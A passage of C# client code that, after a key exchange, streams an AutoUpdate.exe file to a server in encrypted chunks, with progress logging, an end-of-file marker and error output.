                    net.SendEncryptedStringToServer(Protocol.FunctionalMessages.UpdateProcess.Update);

                    // Send file info
                    FileInfo fileInfo = new FileInfo(path);
                    string msg = $"{fileInfo.Length}{Protocol.Delimiters.Program}AutoUpdate.exe";
                    net.SendEncryptedStringToServer(msg);

                    Console.WriteLine($"Sending update: {fileInfo.Length / 1024}KB");

                    Thread.Sleep(100);

                    long totalSent = 0;
                    int chunkCount = 0;

                    using (FileStream fs = new FileStream(path, FileMode.Open, FileAccess.Read))
                    {
                        int ChunkSize = 4096 * 100;
                        byte[] buffer = new byte[ChunkSize];
                        int bytesRead;

                        while ((bytesRead = fs.Read(buffer, 0, buffer.Length)) > 0)
                        {
                            chunkCount++;
                            byte[] chunk = new byte[bytesRead];
                            Array.Copy(buffer, chunk, bytesRead);
                            net.SendEncryptedLenAndBytesToServer(chunk);

                            totalSent += bytesRead;

                            if (totalSent % 102400 < ChunkSize)
                            {
                                Console.WriteLine($"Progress: {totalSent / 1024}KB / {fileInfo.Length / 1024}KB sent...");
                            }

                            Thread.Sleep(2);
                        }
                    }
                    
                    Console.WriteLine("Sending EOF marker...");
                    net.SendEncryptedStringToServer("0");

                    Console.WriteLine($"Update sent successfully: {chunkCount} chunks, {totalSent / 1024}KB total");

                    ServerFunction(sock, key);
                }
                catch (Exception ex)
                {
                    Console.WriteLine($"Error sending update: {ex.Message}");
                    Console.WriteLine($"Stack trace: {ex.StackTrace}");
                }
            }
        }
        else
        {
            Console.WriteLine("Key Exchange Failed.");
        }
    }
}